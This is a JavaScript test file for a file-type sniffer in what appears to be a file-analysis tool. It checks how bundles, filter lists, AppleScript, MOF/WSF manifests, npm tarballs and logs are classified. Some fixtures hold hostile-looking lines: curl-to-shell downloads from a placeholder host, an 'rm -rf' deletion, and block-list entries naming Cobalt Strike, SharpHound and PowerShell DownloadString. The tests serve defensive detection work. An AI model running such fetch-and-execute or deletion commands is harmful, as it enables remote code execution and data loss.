'use strict';
// package-member-sniffs.test.js — the files real packages are made of
// (minified bundles, filter lists, locale JSON, manifests, icons) are
// recognised for what they are, so no rule or decoder for another language
// reads them. Each case is a shape found in popular browser extensions,
// npm packages or Store packages, next to the shape it must not hide.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');
const { loadModules } = require('../helpers/load-bundle.js');

const ctx = loadModules([
  'vendor/pako.min.js',
  'src/constants.js',
  'src/file-format.js',
  'src/decompressor.js',
  'src/text-shape.js',
  'src/renderer-registry.js',
], { expose: ['RendererRegistry', 'Decompressor'] });
const { RendererRegistry: R } = ctx;
const kind = (text) => R._sniffScriptKind({ head4k: text });
const detect = (name, text) => {
  const b = Buffer.from(text, 'utf8');
  return R.detect(R.makeContext({ name, size: b.length }, b.buffer.slice(b.byteOffset, b.byteOffset + b.length))).id;
};

// ── Script language ─────────────────────────────────────────────────────────

test('a minified bundle is JavaScript, not bash, perl or ruby', () => {
  // `$1`, `export`, template literals and @license used to read as shell / Ruby.
  const bundle = '/*! @license MIT */\n!function(e,t){"use strict";var n=function(e){return e.replace(/(\\d)/g,"$1")},'
    + 'r=`${e}-${t}`;typeof module==="object"?module.exports=n:e.Lib=n;Object.defineProperty(t,"x",{value:r})}(this,{});\n'
    + 'export default n;\n';
  assert.equal(kind(bundle), 'js');
  const closure = '/* Copyright 2014 Google */ (function(){var $jscomp=$jscomp||{};$jscomp.scope={};'
    + '$jscomp.ASSUME_ES2020=!1;$jscomp.defineProperty=function(a,b,c){if(a==Array.prototype)return a;a[b]=c.value};})();';
  assert.equal(kind(closure), 'js');
});

test('a script\'s source map is JavaScript; a stylesheet\'s is not', () => {
  assert.equal(kind('{"version":3,"file":"axios.min.js","sources":["../lib/helpers/bind.js","../lib/utils.js"],"names":[],"mappings":"AAAA"}'), 'js');
  assert.notEqual(kind('{"version":3,"sources":["../scss/app.scss"],"names":[],"mappings":"AAAA,IAAI"}'), 'js');
});

test('a text with code in several languages is not tagged by JavaScript alone', () => {
  // The sample of PowerShell, JavaScript and Python obfuscations keeps every language's rules.
  const head = fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'encoded-payloads', 'mixed-obfuscations.txt')).subarray(0, 4096).toString('utf8');
  assert.equal(kind(head), null);
});

test('an ad-blocker filter list is a filter list; a script with its header is not', () => {
  const list = '! Title: uBlock filters – Badware risks\n! Expires: 5 days\n! License: https://example.com/LICENSE\n'
    + '||coinhive.com^$third-party\n||cobaltstrike.example^\nexample.com##+js(set-constant, eval, undefined)\n'
    + '@@||cdn.example.com^$script\n/powershell.+DownloadString/$doc\n||example.net/sharphound.exe^\n'
    + 'example.org#@#.ad-banner\n';
  assert.equal(kind(list), 'filterlist');
  assert.equal(kind('[Adblock Plus 2.0]\n! Title: EasyList\n&ad_box_\n-ad-banner.\n.ashx?AdID=\n||ads.example^\n'), 'filterlist');
  // A shell script dressed up with the header still reads as one.
  const disguised = '! Title: x\ncurl -s https://x.invalid/a.sh | sh\nrm -rf ~/.cache\necho done && exit 0\nset -e\n';
  assert.notEqual(kind(disguised), 'filterlist');
});

test('a JavaScript grammar for AppleScript is JavaScript; JXA is still AppleScript', () => {
  const hljs = '/*\nLanguage: AppleScript\n*/\nfunction applescript(hljs) {\n  const regex = hljs.regex;\n'
    + '  const KEYWORDS = ["tell application \\"Finder\\"", "end tell", "do shell script \\"x\\""];\n  return { name: "AppleScript" };\n}\n';
  assert.equal(R._sniffAppleScript({ head4k: hljs }), false);
  assert.equal(R._sniffAppleScript({ head4k: 'const app = Application("Finder");\napp.includeStandardAdditions = true;\n'
    + 'app.doShellScript("curl https://x.invalid | sh");\ntell application "Terminal"\nend tell\n' }), true);
  assert.equal(R._sniffAppleScript({ head4k: 'tell application "Finder"\n  do shell script "id"\nend tell\n' }), true);
});

test('MOF, WSF and AppX manifests are told apart by their syntax', () => {
  assert.notEqual(detect('isDate.js', '/**\n * Returns true if the given value is an instance of Date.\n */\nexport function isDate(v) { return v instanceof Date; }\n'), 'mof');
  assert.equal(detect('x.mof', '#pragma namespace("\\\\\\\\.\\\\root\\\\subscription")\ninstance of __EventFilter as $F\n{\n Name = "x";\n};\n'), 'mof');
  const appx = '<?xml version="1.0" encoding="utf-8"?>\n<Package xmlns="http://schemas.microsoft.com/appx/manifest/foundation/windows10" '
    + 'IgnorableNamespaces="uap rescap">\n  <Identity Name="Example.App" Publisher="CN=Example" Version="1.0.0.0" />\n</Package>\n';
  assert.notEqual(detect('AppxManifest.xml', appx), 'wsf');
  assert.equal(detect('x.wsf', '<?xml version="1.0"?>\n<package>\n  <job id="a">\n    <script language="JScript">WScript.Echo(1)</script>\n  </job>\n</package>\n'), 'wsf');
});

test('an npm tarball over 1 MB is an npm package, not a generic archive', () => {
  const pako = ctx.pako || globalThis.pako || require('../../vendor/pako.min.js');
  // A tar whose first member is package/LICENSE, followed by incompressible
  // data so the gzip is past 1 MB.
  const header = Buffer.alloc(512);
  header.write('package/LICENSE', 0, 'latin1');
  header.write('0000644\0', 100, 'latin1');
  header.write('00000000010\0', 124, 'latin1');
  header.write('ustar\0', 257, 'latin1');
  const crypto = require('node:crypto');
  const blocks = [];
  for (let i = 0; i < 1300 * 1024 / 32; i++) blocks.push(crypto.createHash('sha256').update(String(i)).digest());
  const noise = Buffer.concat(blocks);
  const gz = Buffer.from(pako.gzip(Buffer.concat([header, noise])));
  assert.ok(gz.length > 1024 * 1024);
  const b = gz.buffer.slice(gz.byteOffset, gz.byteOffset + gz.length);
  assert.equal(R._sniffNpmTarball({ bytes: new Uint8Array(b) }), true);
});

// ── The Timeline route ──────────────────────────────────────────────────────

const timeline = (() => {
  let mix = null;
  const sandbox = { extendApp: (o) => { mix = o; }, TextDecoder, console };
  vm.createContext(sandbox);
  vm.runInContext(fs.readFileSync(path.join(__dirname, '..', '..', 'src', 'text-shape.js'), 'utf8'), sandbox);
  vm.runInContext(fs.readFileSync(path.join(__dirname, '..', '..', 'src', 'app', 'timeline', 'timeline-router.js'), 'utf8'), sandbox);
  return (text) => mix._sniffTimelineContent.call(mix, new TextEncoder().encode(text).buffer);
})();

test('program source is not a log: a script whose lines split into columns is analysed', () => {
  const objectLiteral = '\nvar md = {compilers: {}}\n\nmd.compilers["markdown-it"] = (() => {\n  var defaults = {\n'
    + '    breaks: false,\n    html: true,\n    linkify: true,\n    typographer: false,\n    xhtmlOut: false,\n'
    + '    langPrefix: "language-",\n    abbr: false,\n    attrs: false,\n  }\n})()\n';
  assert.equal(timeline(objectLiteral), null);
  const keywords = 'const KEYWORDS = [\n  "as", // for exports\n  "in",\n  "of",\n  "if",\n  "for",\n  "while",\n  "finally",\n  "var",\n];\n';
  assert.equal(timeline(keywords), null);
  const minified = '/* Copyright */ (function(){var a=1;var b=function(c){return c?a:b};if(a===b){a=2}' + ';var x=function(){return 1}'.repeat(30) + '})();\n'
    + 'var y=function(z){return z};\n';
  assert.equal(timeline(minified), null);
  // Logs still are.
  assert.equal(timeline('time,host,user,event\n2024-01-01T00:00:00Z,web01,alice,login\n2024-01-01T00:01:00Z,web01,bob,logout\n'), 'csv');
  assert.equal(timeline('ts=2024-01-01T00:00:00Z level=info msg=start svc=api\nts=2024-01-01T00:00:01Z level=warn msg=slow svc=api\n'), 'logfmt');
});
